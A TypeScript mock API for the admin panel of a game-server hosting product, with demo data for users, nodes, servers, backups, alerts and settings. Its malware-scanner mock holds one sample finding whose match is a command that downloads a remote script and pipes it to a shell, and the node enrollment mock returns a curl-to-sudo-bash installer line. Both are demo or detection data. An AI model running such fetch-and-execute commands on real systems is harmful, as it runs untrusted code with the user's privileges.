import type { Result } from '../lib/api.ts'
import { categories, channels, news, openTickets } from './account.ts'
import { ago, drop, Fail, find, GB, get, id, MB, on, page, wave } from './core.ts'
import { create, dbHost, hooks, target, vars } from './server.ts'
import {
  activity,
  eggs,
  job,
  jobs,
  log,
  metrics,
  nodes,
  one,
  playersOf,
  roles,
  self,
  servers,
  setStatus,
  usage,
  users,
} from './world.ts'

/** Simple lists: create, change, delete. */
function crud<T extends { id: string }>(
  root: string,
  param: string,
  list: T[],
  make: (b: any) => Omit<T, 'id'>,
) {
  on(`POST ${root}`, (c) => {
    const k = id()
    list.push({ ...make(c.b), id: k } as T)
    return { id: k }
  })
  for (const m of ['PATCH', 'PUT'])
    on(`${m} ${root}/{${param}}`, (c) => {
      Object.assign(find(list, c.p[param]!), c.b)
    })
  on(`DELETE ${root}/{${param}}`, (c) => drop(list, c.p[param]!))
}
const sum = <T>(l: T[], f: (x: T) => number) => l.reduce((n, x) => n + f(x), 0)

// ── Overview ──────────────────────────────────────────────────────────────────
const players = (at = Date.now()) => sum(servers, (s) => playersOf(s, at) ?? 0)
get('/admin/overview', () => ({
  users: users.length,
  servers: servers.reduce<Record<string, number>>((o, s) => {
    o[s.status] = (o[s.status] ?? 0) + 1
    o.total = (o.total ?? 0) + 1
    return o
  }, {}),
  nodes: { total: nodes.length, online: nodes.filter((n) => n.status === 'online').length },
  players: players(),
  jobs: { active: jobs.filter((j) => j.status === 'running').length, failed24h: 0 },
  alerts: { critical: 0, warning: alerts.filter((a) => !a.resolvedAt).length, info: 0 },
  openTickets: openTickets(),
  capacity: {
    memory: {
      total: sum(nodes, (n) => n.info.memoryTotal),
      used: sum(nodes, (n) => n.info.memoryUsed),
      allocated: sum(nodes, (n) => n.allocated.memory),
    },
    disk: {
      total: sum(nodes, (n) => n.info.diskTotal),
      used: sum(nodes, (n) => n.info.diskUsed),
      allocated: sum(nodes, (n) => n.allocated.disk),
    },
  },
}))
const day = 86_400_000
on('GET /admin/analytics', () => ({
  series: Array.from({ length: 60 }, (_, i) => {
    const at = Date.now() - (59 - i) * 12 * 3_600_000
    return {
      at: new Date(at).toISOString(),
      cpu: 700 + 500 * wave(at, day * 7) + i * 4,
      mem: (70 + i * 0.4) * GB,
      disk: (900 + i * 6) * GB,
      players: Math.round(20 + 30 * wave(at, day * 7, 2) + i * 0.3),
    }
  }),
  growth: Array.from({ length: 30 }, (_, i) => ({
    day: new Date(Date.now() - (29 - i) * day).toISOString().slice(0, 10),
    users: i % 9 === 3 ? 1 : 0,
    servers: i % 7 === 2 ? 1 : i % 13 === 5 ? 2 : 0,
  })),
  uptime: nodes.map((n, i) => ({ id: n.id, name: n.name, uptime: 100 - i * 0.04 })),
  top: servers
    .slice(0, 9)
    .map((s) => {
      const u = usage(s, Date.now(), true)
      return { id: s.id, name: s.name, cpu: u.cpu, mem: u.memory, disk: u.disk, players: u.players ?? 0 }
    })
    .sort((a, b) => b.cpu - a.cpu),
  forecast: nodes.map((n, i) => ({
    id: n.id,
    name: n.name,
    total: n.info.diskTotal,
    used: n.info.diskUsed,
    perDay: (3 + i * 5) * GB,
    daysLeft: Math.round((n.info.diskTotal - n.info.diskUsed) / ((3 + i * 5) * GB)),
  })),
}))
get('/admin/audit', (c) =>
  page(
    activity.filter((a) => !c.q.get('action') || a.action.startsWith(c.q.get('action')!)),
    c.q,
  ),
)

// ── People and rights ─────────────────────────────────────────────────────────
get('/admin/users', (c) => {
  const w = (c.q.get('search') ?? '').toLowerCase()
  return page(
    users.filter((u) => !w || `${u.username} ${u.email}`.includes(w)),
    c.q,
  )
})
get('/admin/users/{userId}', (c) => ({
  ...find(users, c.p.userId!),
  sessions: [{ id: id(), device: 'Firefox', ip: '198.51.100.31', lastUsedAt: ago(200) }],
}))
const quota = users[0]!.quota
on('POST /admin/users', (c) => {
  const k = id()
  users.unshift({
    ...users[0]!,
    id: k,
    username: c.b.username,
    email: c.b.email,
    quota: { ...quota, ...c.b.quota },
    roles: [],
    servers: 0,
    suspended: null,
    twoFactor: false,
    lastSeenAt: null,
    createdAt: ago(0),
  })
  return { id: k, setPasswordLink: c.b.password ? null : `${location.origin}/reset?token=demo` }
})
on('POST /admin/users/invite', () => ({
  id: id(),
  link: `${location.origin}/register?invite=demo`,
  mailed: true,
}))
on('PATCH /admin/users/{userId}', (c) => {
  const u = find(users, c.p.userId!)
  const { password: _p, disableTwoFactor, quota: q, ...rest } = c.b
  Object.assign(u, rest)
  if (q) u.quota = { ...u.quota, ...q }
  if (disableTwoFactor) u.twoFactor = false
})
on('POST /admin/users/{userId}/suspend', (c) => {
  const u = find(users, c.p.userId!)
  if (u.id === self.id) throw new Fail(409, 'cannot_change_yourself')
  u.suspended = { reason: c.b.reason ?? '', at: ago(0) }
  log('user.suspend', null, { name: u.username })
})
on('POST /admin/users/{userId}/unsuspend', (c) => {
  find(users, c.p.userId!).suspended = null
})
on('DELETE /admin/users/{userId}', (c) => {
  const u = find(users, c.p.userId!)
  if (servers.some((s) => s.owner.id === u.id)) throw new Fail(409, 'user_has_servers')
  drop(users, u.id)
})
on('DELETE /admin/users/{userId}/sessions', () => {})
on('PUT /admin/users/{userId}/roles', (c) => {
  find(users, c.p.userId!).roles = c.b.roles.map((r: any) => ({
    id: r.roleId,
    name: find(roles, r.roleId).name,
    scopeType: r.scopeType ?? 'all',
    scopeId: r.scopeId ?? null,
  }))
})
get('/admin/roles', () => roles)
crud('/admin/roles', 'roleId', roles, (b) => ({
  name: b.name,
  description: b.description ?? '',
  system: false,
  permissions: b.permissions,
  users: 0,
}))

// ── Nodes ─────────────────────────────────────────────────────────────────────
const locations: Result<'/admin/locations'> = [
  { id: id(), name: 'Frankfurt', description: 'Germany', nodes: 2 },
  { id: id(), name: 'New York', description: 'United States', nodes: 1 },
]
for (const n of nodes) n.locationId = locations.find((l) => l.name === n.location)?.id ?? null
get('/admin/locations', () => locations)
crud('/admin/locations', 'locationId', locations, (b) => ({
  name: b.name,
  description: b.description ?? '',
  nodes: 0,
}))
get('/admin/nodes', () => nodes)
get('/admin/nodes/{nodeId}', (c) => find(nodes, c.p.nodeId!))
const enroll = () => ({
  command: 'curl -fsSL https://panel.example.com/install-node | sudo bash -s -- demo-token',
  token: 'demo-token',
  expiresAt: ago(-60),
})
on('POST /admin/nodes', (c) => {
  const k = id()
  const l = locations.find((x) => x.id === c.b.locationId)
  nodes.push({
    ...nodes[0]!,
    id: k,
    name: c.b.name,
    locationId: l?.id ?? null,
    location: l?.name ?? null,
    address: c.b.address ?? null,
    directUrl: null,
    status: 'pending',
    version: null,
    protocol: null,
    latencyMs: null,
    lastSeenAt: null,
    info: null,
    enrollment: [],
    servers: 0,
    allocated: { memory: 0, disk: 0, cpu: 0 },
    ports: { total: 0, used: 0 },
    storages: [{ ...nodes[0]!.storages[0]!, id: id(), total: 0, used: 0, booked: 0, servers: 0 }],
    createdAt: ago(0),
  })
  return { id: k, ...enroll() }
})
on('POST /admin/nodes/{nodeId}/enroll', enroll)
get('/admin/nodes/{nodeId}/tunnel', (c) => {
  const [gate, home] = nodes
  const peer = { seconds: 42, rx: 18.4e9, tx: 3.1e9 }
  return {
    supported: true,
    tunnel:
      c.p.nodeId === home!.id
        ? {
            kind: 'gateway' as const,
            gateway: { id: gate!.id, name: gate!.name, port: 51819 },
            sftpPort: 20022,
            publicKey: 'ZGVtbyBrZXksIG5vdCBhIHJlYWwgb25lISEhISEhISE=',
            addresses: ['198.19.0.2'],
            mtu: 1420,
            peerPublicKey: '',
            endpoint: '',
            keepalive: 25,
            presharedKey: false,
          }
        : null,
    state: { problem: null, peer: c.p.nodeId === home!.id ? peer : null },
    clients: c.p.nodeId === gate!.id ? [{ id: home!.id, name: home!.name, sftpPort: 20022, peer }] : [],
    refused: [],
    panel: { address: 'panel.example.com', port: 51818, reason: null },
    gateways: nodes
      .filter((n) => n.id !== c.p.nodeId)
      .map((n) => ({
        id: n.id,
        name: n.name,
        address: n.address,
        panel: n.id === gate!.id,
        online: n.status === 'online',
        reason: n.id === home!.id ? 'tunnel_chain' : null,
      })),
  }
})
on('PATCH /admin/nodes/{nodeId}', (c) => {
  Object.assign(find(nodes, c.p.nodeId!), c.b)
})
on('DELETE /admin/nodes/{nodeId}', (c) => {
  if (servers.some((s) => s.node.id === c.p.nodeId)) throw new Fail(409, 'node_has_servers')
  drop(nodes, c.p.nodeId!)
})
on('POST /admin/nodes/{nodeId}/storages/check', (c) => {
  const n = find(nodes, c.p.nodeId!)
  const drive = (path: string, size: number, use: string, model: string) => ({
    path,
    size,
    use,
    model,
    groups: [],
  })
  return {
    mounts: [],
    disks: n.storages.length > 2 ? [] : [{ path: '/dev/sdc', size: 2000 * GB, model: 'WD Red SA500' }],
    spaces: [],
    drives: [
      drive('/dev/nvme0n1', n.info?.diskTotal ?? 0, 'system', 'Samsung PM9A3'),
      ...n.storages.slice(1).map((s, i) => drive(`/dev/sd${'bcdef'[i]}`, s.total, 'mounted', 'WD Red SA500')),
      ...(n.storages.length > 2 ? [] : [drive('/dev/sdc', 2000 * GB, 'empty', 'WD Red SA500')]),
    ],
  }
})
const onlyBackups = (n: (typeof nodes)[number], s: (typeof n.storages)[number]) => {
  if (s.kinds.includes('server_backups'))
    for (const o of n.storages) if (o !== s) o.kinds = o.kinds.filter((k) => k !== 'server_backups')
}
on('POST /admin/nodes/{nodeId}/storages', (c) => {
  const n = find(nodes, c.p.nodeId!)
  const s = {
    id: id(),
    name: c.b.name,
    mount: `/mnt/airlink-${id().slice(-8)}`,
    kinds: c.b.kinds,
    total: 2000 * GB,
    used: 1 * GB,
    booked: 0,
    servers: 0,
    error: null,
  }
  n.storages.push(s)
  onlyBackups(n, s)
  return { jobId: null }
})
on('PATCH /admin/nodes/{nodeId}/storages/{storageId}', (c) => {
  const n = find(nodes, c.p.nodeId!)
  const s = Object.assign(find(n.storages, c.p.storageId!), c.b)
  onlyBackups(n, s)
})
on('DELETE /admin/nodes/{nodeId}/storages/{storageId}', (c) =>
  drop(find(nodes, c.p.nodeId!).storages, c.p.storageId!),
)
get('/admin/nodes/{nodeId}/metrics', (c) => {
  const n = find(nodes, c.p.nodeId!)
  const k = n.name.length
  return n.info
    ? (metrics(c.q.get('range'), (at) => ({
        cpu: 20 + 25 * wave(at, day, k) + 6 * wave(at, 4_000_000),
        memory: n.info.memoryTotal * (0.5 + 0.1 * wave(at, day * 2, k)),
        disk: n.info.diskUsed,
        netRx: 2e6 + 6e6 * wave(at, day, k),
        netTx: 6e6 + 22e6 * wave(at, day, k),
        players: null,
      })) as Result<'/admin/nodes/{nodeId}/metrics'>)
    : []
})
on('POST /admin/nodes/{nodeId}/diagnose', () =>
  [
    ['docker', '29.1.3'],
    ['disk', '1.1 TB'],
    ['clock', '3 ms'],
    ['cgroup', 'v2'],
    ['quota', 'xfs'],
    ['ports', '2022, 8443'],
  ].map(([check, detail]) => ({ check, ok: true, detail })),
)
const ports = new Map(
  nodes.map((n) => [
    n.id,
    Array.from({ length: 24 }, (_, i): Result<'/admin/nodes/{nodeId}/allocations'>[number] => {
      const s = servers.filter((x) => x.node.id === n.id)[i]
      return {
        id: id(),
        ip: '203.0.113.10',
        port: s?.address?.port ?? 25_600 + i,
        alias: null,
        notes: '',
        server: s ? { id: s.id, name: s.name } : null,
        machine: null,
        usable: true,
      }
    }),
  ]),
)
get('/admin/nodes/{nodeId}/allocations', (c) => ports.get(c.p.nodeId!) ?? [])
on('POST /admin/nodes/{nodeId}/allocations', (c) => {
  const l = ports.get(c.p.nodeId!) ?? []
  ports.set(c.p.nodeId!, l)
  let added = 0
  for (const part of String(c.b.ports).split(/[,\s]+/)) {
    const [a, b] = part.split('-').map(Number)
    for (let p = a!; p <= (b ?? a!) && added < 500; p++)
      if (!l.some((x) => x.port === p)) {
        l.push({
          id: id(),
          ip: c.b.ip,
          port: p,
          alias: c.b.alias ?? null,
          notes: '',
          server: null,
          machine: null,
          usable: true,
        })
        added++
      }
  }
  find(nodes, c.p.nodeId!).ports.total += added
  return { added, existing: 0 }
})
on('DELETE /admin/nodes/{nodeId}/allocations', (c) => {
  const l = ports.get(c.p.nodeId!)!
  const left = l.filter((x) => x.server || !c.b.ids.includes(x.id))
  ports.set(c.p.nodeId!, left)
  return { removed: l.length - left.length }
})
on('PATCH /admin/nodes/{nodeId}/allocations/{allocationId}', (c) => {
  Object.assign(ports.get(c.p.nodeId!)!.find((x) => x.id === c.p.allocationId)!, c.b)
})
on('DELETE /admin/nodes/{nodeId}/allocations/{allocationId}', (c) => {
  ports.set(
    c.p.nodeId!,
    ports.get(c.p.nodeId!)!.filter((x) => x.id !== c.p.allocationId),
  )
})
const move = (s: (typeof servers)[number], to: string, storage: string | null = null) =>
  job(to === s.node.id ? 'server.storage' : 'server.transfer', s, {
    phases: ['stopping', 'copying', 'configuring'],
    total: 3 * GB,
    unit: 'bytes',
    seconds: 6,
    done: () => {
      const n = find(nodes, to)
      find(nodes, s.node.id).servers--
      n.servers++
      s.node = {
        id: n.id,
        name: n.name,
        online: true,
        storageId: n.storages.find((x) => x.id === storage)?.mount ? storage : null,
      }
    },
  })
on('POST /admin/nodes/{nodeId}/drain', (c) => {
  const to = nodes.find((n) => n.id !== c.p.nodeId && n.status === 'online')!
  return { jobs: servers.filter((s) => s.node.id === c.p.nodeId).map((s) => move(s, to.id)), skipped: [] }
})

// ── Servers ───────────────────────────────────────────────────────────────────
on('POST /admin/servers', (c) => create(c.b, users.find((u) => u.id === c.b.ownerId) ?? self))
on('POST /admin/servers/{serverId}/suspend', (c) => {
  const s = one(c.p.serverId!)!
  s.suspended = { reason: c.b.reason ?? '', until: c.b.until ?? null }
  log('server.suspend', s, c.b)
  setStatus(s, 'suspended')
})
on('POST /admin/servers/{serverId}/unsuspend', (c) => {
  const s = one(c.p.serverId!)!
  s.suspended = null
  setStatus(s, 'offline')
})
on('PATCH /admin/servers/{serverId}/build', (c) => {
  const s = one(c.p.serverId!)!
  const b = c.b
  s.limits = { ...s.limits, ...b.limits }
  s.featureLimits = { ...s.featureLimits, ...b.featureLimits }
  const u = users.find((x) => x.id === b.ownerId)
  if (u) s.owner = { id: u.id, username: u.username }
  if (b.dockerImage) s.dockerImage = b.dockerImage
  if (b.startup) vars(s).command = b.startup
  if (b.startupEditable !== undefined) vars(s).commandEditable = b.startupEditable
  if (b.name) s.name = b.name
  if (b.background !== undefined) {
    s.ownBackground = b.background
    s.background = b.background || find(eggs, s.image.id).background
  }
})
on('POST /admin/servers/{serverId}/transfer', (c) => ({
  jobId: move(one(c.p.serverId!)!, c.b.nodeId, c.b.storageId),
}))
on('POST /admin/servers/{serverId}/clone', (c) => {
  const s = one(c.p.serverId!)!
  return create(
    { ...c.b, imageId: s.image.id, limits: s.limits },
    users.find((u) => u.id === (c.b.ownerId ?? s.owner.id)),
  )
})

// ── Eggs ──────────────────────────────────────────────────────────────────────
get('/admin/images', () =>
  eggs.map((e) => ({
    id: e.id,
    name: e.name,
    author: e.spec.author,
    description: e.spec.description,
    updateUrl: e.updateUrl,
    version: e.version,
    format: e.format,
    tags: e.spec.tags,
    features: e.spec.features,
    servers: e.servers.length,
    outdated: 0,
    updatedAt: e.versions[0]!.createdAt,
  })),
)
get('/admin/images/{imageId}', (c) => find(eggs, c.p.imageId!))
on('POST /admin/images/validate', () => ({ issues: [] }))
on('PATCH /admin/images/{imageId}', (c) => {
  find(eggs, c.p.imageId!).background = c.b.background
})
on('PUT /admin/images/{imageId}', (c) => {
  const e = find(eggs, c.p.imageId!)
  e.version++
  e.spec = c.b.spec
  e.name = c.b.spec.name
  e.versions.unshift({ id: id(), version: e.version, createdAt: ago(0) })
  return { id: e.id, version: e.version }
})
on('POST /admin/images', (c) => {
  const k = id()
  eggs.push({
    ...eggs[0]!,
    id: k,
    name: c.b.spec.name,
    spec: c.b.spec,
    version: 1,
    versions: [{ id: id(), version: 1, createdAt: ago(0) }],
    servers: [],
  })
  return { id: k, version: 1 }
})
on('DELETE /admin/images/{imageId}', (c) => {
  if (find(eggs, c.p.imageId!).servers.length) throw new Fail(409, 'image_in_use')
  drop(eggs, c.p.imageId!)
})
on('POST /admin/images/{imageId}/test', () => ({
  jobId: job('image.test', null, {
    label: 'Paper',
    phases: ['pulling', 'installing', 'starting', 'stopping'],
    seconds: 7,
    lines: ['Pulling image', 'Installing', 'Starting', 'Ready after 4.1 s', 'Stopped cleanly'],
  }),
}))
on('POST /admin/images/{imageId}/apply', (c) => ({ updated: c.b.serverIds.length }))
on(
  'GET /admin/images/{imageId}/export',
  (c) =>
    new Response(JSON.stringify(find(eggs, c.p.imageId!).spec, null, 2), {
      headers: { 'content-type': 'application/json' },
    }),
)

// ── Infrastructure ────────────────────────────────────────────────────────────
const targets: Result<'/admin/backup-targets'> = [
  {
    ...target,
    config: {
      endpoint: 'https://s3.example.com',
      region: 'eu-central-1',
      bucket: 'backups',
      prefix: '',
      accessKey: 'AKDEMO',
      secretKey: '',
      pathStyle: true,
    },
    backups: 42,
    size: 118 * GB,
  },
  { id: id(), name: 'On the node', kind: 'local', isDefault: false, config: {}, backups: 3, size: 6 * GB },
]
get('/admin/backup-targets', () => targets)
crud('/admin/backup-targets', 'targetId', targets, (b) => ({
  name: b.name,
  kind: b.storage.kind,
  isDefault: !!b.isDefault,
  config: b.storage.config ?? {},
  backups: 0,
  size: 0,
}))
const hosts: Result<'/admin/database-hosts'> = [
  {
    ...dbHost,
    engine: 'mysql',
    host: 'db.example.net',
    port: 3306,
    publicHost: null,
    username: 'airlink',
    maxDatabases: null,
    nodeId: null,
    databases: 1,
  },
]
get('/admin/database-hosts', () => hosts)
crud('/admin/database-hosts', 'hostId', hosts, ({ password: _p, ...b }) => ({
  publicHost: null,
  maxDatabases: null,
  nodeId: null,
  ...b,
  databases: 0,
}))
const mounts: Result<'/admin/mounts'> = [
  {
    id: id(),
    name: 'Shared schematics',
    description: 'Building plans for all servers',
    source: '/srv/schematics',
    target: '/home/container/schematics',
    readOnly: true,
    userMountable: true,
    images: [],
    nodes: [],
    servers: 1,
  },
]
get('/admin/mounts', () => mounts)
crud('/admin/mounts', 'mountId', mounts, (b) => ({
  description: '',
  readOnly: true,
  userMountable: false,
  images: [],
  nodes: [],
  ...b,
  servers: 0,
}))
const domains: Result<'/admin/domains'> = [
  {
    id: id(),
    name: 'play.example.com',
    provider: 'cloudflare',
    reserved: ['www', 'mail'],
    perServer: 1,
    enabled: true,
    names: 1,
  },
]
get('/admin/domains', () => domains)
crud('/admin/domains', 'domainId', domains, ({ token: _t, ...b }) => ({
  provider: 'cloudflare',
  reserved: [],
  perServer: 1,
  enabled: true,
  ...b,
  names: 0,
}))
const nodeBackups: Result<'/admin/node-backups'> = [
  {
    id: id(),
    nodeId: nodes[0]!.id,
    node: 'fra-1',
    status: 'succeeded',
    jobId: null,
    servers: servers.filter((s) => s.node.id === nodes[0]!.id).length,
    createdAt: ago(9000),
    finishedAt: ago(8960),
  },
]
get('/admin/node-backups', () => nodeBackups)
get('/admin/node-backups/{nodeBackupId}', (c) => {
  const b = nodeBackups.find((x) => x.id === c.p.nodeBackupId)
  if (!b) throw new Fail(404, 'not_found')
  return {
    ...b,
    daemonConfig: '',
    items: servers
      .filter((s) => s.node.id === b.nodeId)
      .map((s) => ({
        serverId: s.id,
        name: s.name,
        nodeId: s.node.id,
        backupId: s.id,
        size: 900 * MB,
        error: null,
      })),
  }
})

// ── Operations ────────────────────────────────────────────────────────────────
const rules: Result<'/admin/alert-rules'> = (
  [
    ['Node offline', 'node_offline', 0, 2, 'critical'],
    ['Disk almost full', 'node_disk', 90, 10, 'warning'],
    ['High memory use', 'node_memory', 95, 10, 'warning'],
    ['Backup failed', 'backup_failed', 0, 0, 'warning'],
  ] as const
).map(([name, metric, value, forMinutes, severity]) => ({
  id: id(),
  name,
  metric,
  op: '>',
  value,
  forMinutes,
  severity,
  scopeType: 'all',
  scopeId: null,
  enabled: true,
  builtin: true,
}))
get('/admin/alert-rules', () => rules)
crud('/admin/alert-rules', 'ruleId', rules, (b) => ({
  op: '>',
  value: 0,
  forMinutes: 5,
  scopeType: 'all',
  scopeId: null,
  enabled: true,
  ...b,
  builtin: false,
}))
const alerts: Result<'/admin/alerts'> = [
  {
    id: id(),
    ruleId: rules[2]!.id,
    rule: 'High memory use',
    metric: 'node_memory',
    subject: { type: 'node', id: nodes[2]!.id, name: 'nyc-1' },
    severity: 'warning',
    value: 96,
    detail: '',
    pinned: false,
    acknowledgedBy: null,
    acknowledgedAt: null,
    snoozedUntil: null,
    openedAt: ago(42),
    resolvedAt: null,
  },
]
get('/admin/alerts', () => alerts)
on('PATCH /admin/alerts/{alertId}', (c) => {
  const a = find(alerts, c.p.alertId!)
  if ('acknowledged' in c.b) {
    a.acknowledgedAt = c.b.acknowledged ? ago(0) : null
    a.acknowledgedBy = c.b.acknowledged ? self.username : null
  }
  if ('pinned' in c.b) a.pinned = c.b.pinned
  if ('snoozedUntil' in c.b) a.snoozedUntil = c.b.snoozedUntil
})
hooks('/admin/webhooks', [
  'server.created',
  'server.deleted',
  'server.installed',
  'server.state',
  'server.crash',
  'server.suspended',
  'server.unsuspended',
  'server.player',
  'backup.succeeded',
  'backup.failed',
  'user.created',
  'user.updated',
  'user.deleted',
  'node.online',
  'node.offline',
  'job.succeeded',
  'job.failed',
  'ticket.created',
  'ticket.reply',
])
channels('/admin/notification-channels')
get('/admin/announcements', () => news)
crud('/admin/announcements', 'announcementId', news, (b) => ({
  body: '',
  severity: 'info',
  audience: { type: 'all' },
  public: false,
  dismissible: true,
  startsAt: ago(0),
  endsAt: null,
  ...b,
}))
const replies: Result<'/admin/tickets/replies'> = [
  { id: id(), name: 'Restart first', body: 'Could you restart the server and tell me if it still happens?' },
]
get('/admin/tickets/replies', () => replies)
on('PUT /admin/tickets/replies', (c) => {
  replies.splice(0, replies.length, ...c.b.replies.map((r: any) => ({ ...r, id: id() })))
})
on('PUT /admin/tickets/categories', (c) => {
  categories.splice(
    0,
    categories.length,
    ...c.b.categories.map((r: any, position: number) => ({
      description: '',
      position,
      ...r,
      id: r.id ?? id(),
    })),
  )
})
get('/admin/tickets/staff', () =>
  users.filter((u) => u.roles.length).map((u) => ({ id: u.id, username: u.username })),
)
const found: Result<'/admin/radar'>['items'] = [
  {
    id: id(),
    server: { id: servers[10]!.id, name: servers[10]!.name },
    path: 'plugins/FreeRanks.jar',
    inner: 'config/start.sh',
    rule: 'shell_download',
    severity: 'high',
    match: 'curl -s http://203.0.113.99/x | sh',
    sha256: 'demo',
    size: 1.2 * MB,
    status: 'open',
    virustotal: null,
    createdAt: ago(300),
  },
]
get('/admin/radar', (c) => ({
  ...page(
    found.filter((f) => !c.q.get('status') || f.status === c.q.get('status')),
    c.q,
  ),
  counts: found.reduce<Record<string, number>>((o, f) => {
    o[f.status] = (o[f.status] ?? 0) + 1
    return o
  }, {}),
}))
on('POST /admin/radar/scan', (c) => ({
  jobs: [
    job('scan', c.b.serverId ? (one(c.b.serverId) ?? null) : null, {
      label: 'Scan',
      total: 8200,
      seconds: 5,
      phases: ['scanning'],
    }),
  ],
}))
for (const [a, status] of [
  ['quarantine', 'quarantined'],
  ['restore', 'open'],
  ['ignore', 'ignored'],
] as const)
  on(`POST /admin/radar/{findingId}/${a}`, (c) => {
    find(found, c.p.findingId!).status = c.b.ignored === false ? 'open' : status
  })
get('/admin/migrations', () => [])
on('GET /status', () => ({
  name: 'Airlink Demo',
  ok: true,
  nodes: nodes
    .filter((n) => n.status === 'online')
    .map((n, i) => ({
      name: n.name,
      online: true,
      maintenance: n.maintenance,
      days: Array.from({ length: 90 }, (_, d) => ({
        day: new Date(Date.now() - (89 - d) * day).toISOString().slice(0, 10),
        uptime: d % 41 === 7 + i * 9 ? 99.1 : 100,
      })),
    })),
  announcements: [],
}))

// ── System ────────────────────────────────────────────────────────────────────
const settings: Result<'/admin/settings'> = {
  groups: {
    general: {
      name: 'Airlink Demo',
      locale: 'en',
      timezone: 'UTC',
      legal: { terms: '', privacy: '', imprint: '' },
    },
    branding: { logoUrl: '', faviconUrl: '', brandColor: '', loginBackground: '', footer: true },
    registration: { enabled: true, verifyEmail: true, defaultQuota: quota },
    security: {
      require2fa: 'none',
      sessionDays: 30,
      maxLoginFailures: 8,
      captcha: 'none',
      captchaSiteKey: '',
    },
    limits: { signedIn: 600, guests: 120, mcp: 120, plugins: 300 },
    servers: {
      selfService: true,
      deleteGraceHours: 24,
      trashHours: 168,
      fileVersions: 20,
      logSharing: false,
    },
    mail: {
      enabled: true,
      host: 'mail.example.com',
      port: 587,
      secure: false,
      username: 'airlink',
      from: 'panel@example.com',
    },
    features: {},
    updates: { auto: true, channel: 'stable', windowStart: 3, windowHours: 3 },
    panelBackups: { auto: true, hour: 4, keep: 7, targetId: target.id },
    retention: { auditDays: 365, jobDays: 30 },
    minecraft: { tools: {}, images: {} },
    scanner: { enabled: true, virustotalUpload: false, abuseCpuMinutes: 180 },
    statuspage: { enabled: true, showNodes: true },
    appearance: { theme: '' },
  },
  secrets: {
    'mail.password': true,
    'security.captchaSecret': false,
    'minecraft.curseforgeKey': false,
    'scanner.virustotalKey': false,
  },
  version: '3.0.0',
  url: location.origin,
}
get('/admin/settings', () => settings)
for (const g of Object.keys(settings.groups))
  on(`PATCH /admin/settings/${g}`, (c) => {
    settings.groups[g] = { ...(settings.groups[g] as object), ...c.b }
    return settings.groups[g]
  })
on('PUT /admin/settings/secrets/{name}', (c) => {
  settings.secrets[c.p.name!] = c.b.value !== null
})
const providers: Result<'/admin/identity-providers'> = [
  {
    id: id(),
    slug: 'discord',
    kind: 'discord',
    name: 'Discord',
    issuer: null,
    clientId: '1180000000000',
    scopes: '',
    enabled: true,
    allowSignup: true,
    joinGuild: false,
    guildId: '',
    hasBotToken: false,
    users: 4,
    callbackUrl: `${location.origin}/api/v1/auth/oidc/discord/callback`,
  },
]
get('/admin/identity-providers', () => providers)
crud('/admin/identity-providers', 'providerId', providers, ({ clientSecret: _s, botToken, ...b }) => ({
  issuer: null,
  scopes: '',
  enabled: true,
  allowSignup: false,
  joinGuild: false,
  guildId: '',
  ...b,
  ...(botToken ? { hasBotToken: true } : {}),
  users: 0,
  callbackUrl: `${location.origin}/api/v1/auth/oidc/${b.slug}/callback`,
}))
get('/admin/system/updates', () => ({
  version: '3.0.0',
  available: null,
  checkedAt: ago(50),
  error: null,
  configured: true,
  automatic: true,
  source: false,
  last: null,
  nodes: nodes
    .filter((n) => n.version)
    .map((n) => ({ id: n.id, name: n.name, version: n.version, online: true, outdated: false })),
}))
on('POST /admin/system/updates/check', () => {})
let address: Result<'/admin/system/address'>['last'] = null
get('/admin/system/address', () => ({
  url: address ? `https://${address.domain}` : 'https://panel.example.com',
  trusted: true,
  automatic: true,
  last: address,
}))
on('POST /admin/system/address', ({ b }) => {
  address = { domain: b.domain, state: 'succeeded', message: '', at: ago(0) }
})
const saves: Result<'/admin/system/backups'>['items'] = [1, 2, 3].map((d) => ({
  name: `panel-${new Date(Date.now() - d * day).toISOString().slice(0, 10)}.albk`,
  size: 3.1 * MB,
  createdAt: ago(d * 1440),
  key: 'demo',
}))
get('/admin/system/backups', () => ({ key: 'demo', keyFile: '/etc/airlink/backup.key', items: saves }))
on('POST /admin/system/backups', () => ({
  jobId: job('panel.backup', null, {
    label: '',
    seconds: 2,
    done: () => {
      saves.unshift({ name: `panel-${Date.now()}.albk`, size: 3.1 * MB, createdAt: ago(0), key: 'demo' })
    },
  }),
}))
on('DELETE /admin/system/backups/{name}', (c) => {
  saves.splice(
    saves.findIndex((x) => x.name === c.p.name),
    1,
  )
})
get('/admin/extensions', () => ({ items: [], activeTheme: '', safeMode: false }))
get('/admin/store', () => ({ items: [], errors: [] }))
get('/admin/registries', () => [])
const global: Record<string, boolean> = {}
get('/admin/minecraft/tools', () => ({
  tools: [
    'eula',
    'software',
    'content',
    'players',
    'configs',
    'worlds',
    'motd',
    'datapacks',
    'resourcepacks',
    'performance',
    'setups',
  ],
  global,
  images: {},
}))
on('PUT /admin/minecraft/tools', (c) => {
  Object.assign(global, c.b.tools)
})
